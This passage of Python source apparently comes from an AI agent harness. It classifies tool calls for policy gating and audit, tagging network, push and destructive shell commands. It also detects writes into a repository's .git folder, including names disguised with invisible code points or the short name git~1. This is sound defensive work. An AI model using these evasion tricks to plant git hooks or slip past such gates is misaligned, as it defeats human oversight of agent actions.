        tags.add("exec:unparsed")
        reasons.append("could not be parsed")
        return CommandClass(KIND_EXEC, frozenset(tags), tuple(reasons))
    for simple in parsed.commands:
        _tag_simple(simple, tags, reasons)
    if not tags and read_only(line):
        return CommandClass(KIND_READ, frozenset(), ())
    if _plain_pipeline(line, lambda c: _reads(c) or _checks(c)) and any(
        _checks(c) for c in parsed.commands
    ):
        tags.add("exec:check")
        reasons.append("runs checks")
    return CommandClass(KIND_EXEC, frozenset(tags), tuple(dict.fromkeys(reasons)))


def _tag_simple(c: SimpleCommand, tags: set[str], reasons: list[str]) -> None:
    name, args = _floor_name(c), c.argv[1:]
    if name in NETWORK_PROGRAMS:
        tags.add("exec:network")
        reasons.append(f"{name} reaches the network")
    sub = _git_subcommand(args)[0] if name == "git" else (args[0] if args else "")
    if sub in NETWORK_SUBCOMMANDS.get(name, frozenset()):
        tags.add("exec:network")
        reasons.append(f"{name} {sub} reaches the network")
    if name == "git" and sub == "push":
        tags.add("exec:vcs-push")
        reasons.append("pushes commits")
    if name in ("rm", "rmdir", "unlink", "truncate") and "exec:destructive" not in tags:
        tags.add("exec:destructive")
        reasons.append("deletes files")
    if name == "git" and sub in ("clean", "checkout", "restore") and _discards(sub, args):
        tags.add("exec:destructive")
        reasons.append(f"git {sub} discards changes")


def _discards(sub: str, args: tuple[str, ...]) -> bool:
    rest = _git_subcommand(args)[1]
    if sub == "clean":
        return any(a.startswith("-") and "f" in a for a in rest)
    # `git checkout -- file` and `git restore file` throw away edits; a branch
    # switch does not.
    return "--" in rest or sub == "restore" or "." in rest


# ------------------------------------------------------------------ specs --


def _asset(name: str, kwargs: Mapping[str, Any]) -> str:
    """What a call touches, for the audit record: its path, its command, its patch's files."""
    for key in ("path", "command", "handle", "key"):
        value = kwargs.get(key)
        if value:
            return str(value)
    if name == "apply_patch":
        return _patch_asset(str(kwargs.get("input", "")))
    return ""


def _patch_asset(patch: str) -> str:
    """The files a patch changes, as one line: ``a.py, old.py -> new.py``.

    Every file the patch adds, updates or deletes, in the order written, and
    where a moved file ends up. ``"patch"`` when it names none.
    """
    names = [f"{path} -> {moved}" if moved else path for path, moved in _patch_files(patch)]
    return ", ".join(dict.fromkeys(names)) or "patch"


#: The tag on a file write into a repository's ``.git``.
GIT_CONTROL_TAG = "exec:vcs-control"

#: The lines of an ``apply_patch`` envelope that name a file, and the one
#: that names where an updated file moves to.
_PATCH_FILE_HEADERS = ("*** Add File: ", "*** Update File: ", "*** Delete File: ")
_PATCH_MOVE_HEADER = "*** Move to: "

#: Code points one file system leaves out when it compares names, so a name
#: that holds them can still be ``.git`` there.
_IGNORED_IN_NAMES = dict.fromkeys(
    map(
        ord,
        "\u200c\u200d\u200e\u200f\u202a\u202b\u202c\u202d\u202e"
        "\u206a\u206b\u206c\u206d\u206e\u206f\ufeff",
    )
)

#: ``.git`` as a file system may fold a name onto it, and its short name on
#: the ones that keep short names.
_GIT_FOLDER_NAMES = frozenset({".git", "git~1"})


def _patch_files(patch: str) -> list[tuple[str, str]]:
    """``(path, moved to)`` for each file a patch names, in order.

    ``moved to`` is empty for a file that stays where it is. The patch is
    read by its header lines alone, so a patch the tool will refuse as
    malformed is still labelled by the files it names.
    """
    files: list[tuple[str, str]] = []
    for line in patch.splitlines():
        if line.startswith(_PATCH_FILE_HEADERS):
            files.append((line.split(": ", 1)[1].strip(), ""))
        elif line.startswith(_PATCH_MOVE_HEADER) and files:
            files[-1] = (files[-1][0], line[len(_PATCH_MOVE_HEADER) :].strip())
    return files


def _written_paths(name: str, kwargs: Mapping[str, Any]) -> list[str]:
    """The paths a file-changing call names: its ``path``, or every file of its patch."""
    if name == "apply_patch":
        files = _patch_files(str(kwargs.get("input", "")))
        return [path for pair in files for path in pair if path]
    path = kwargs.get("path")
    return [str(path)] if path else []


def _in_git_folder(path: str) -> bool:
    """Whether ``path`` is a repository's ``.git`` or lies inside one.

    A git folder holds what git runs later: hooks, and the programs its
    configuration names. The ``.git`` file of a worktree or a submodule
    counts too, because it says which folder that is. The name is compared
    the way a file system may: without regard to case, to a trailing dot or
    space, or to the code points in :data:`_IGNORED_IN_NAMES`.
    """
    for part in re.split(r"[\\/]+", path):
        name = part.translate(_IGNORED_IN_NAMES).rstrip(". ").casefold()
        if name in _GIT_FOLDER_NAMES:
            return True
    return False


def action_spec(name: str, *, environment: str = "unknown") -> ActionSpec:
    """The :data:`~locus.control.action.ActionSpec` for harness tool ``name``.

    A callable, because ``bash`` is not one kind of action: its kind and tags
    come from the command line it is called with. Every action carries the
    tool's own name as a tag, so a policy can still gate a tool by name, and
    the path or command as its asset, so the audit record says what was
    touched. For ``apply_patch`` the asset is the list of files the patch
    changes, with the destination of each move.

    A file-changing call that names a path in a repository's ``.git`` is
    ``workspace.exec`` with :data:`GIT_CONTROL_TAG`, not ``workspace.write``:
    what it changes decides which programs a later ``git status`` starts.
    """
    if name not in TOOL_KINDS:
        raise ValueError(f"no harness tool named {name!r}")

    def derive(tool_name: str, kwargs: Mapping[str, Any]) -> Action:
        tags = {name}
        kind = TOOL_KINDS[name]
        if name == "bash":
            judged = classify_command(str(kwargs.get("command", "")))
            kind, tags = judged.kind, tags | judged.tags
            if kwargs.get("background"):
                tags.add("exec:background")
        elif name == "write_stdin":
            tags.add("exec:stdin")
        elif kind == KIND_WRITE and any(_in_git_folder(p) for p in _written_paths(name, kwargs)):
            kind = KIND_EXEC
            tags.add(GIT_CONTROL_TAG)
        return Action(
            name=tool_name,
            asset=_asset(name, kwargs),
            environment=environment,
            kind=kind,
            tags=frozenset(tags),
        )

    spec: Callable[[str, Mapping[str, Any]], Action] = derive
    return spec
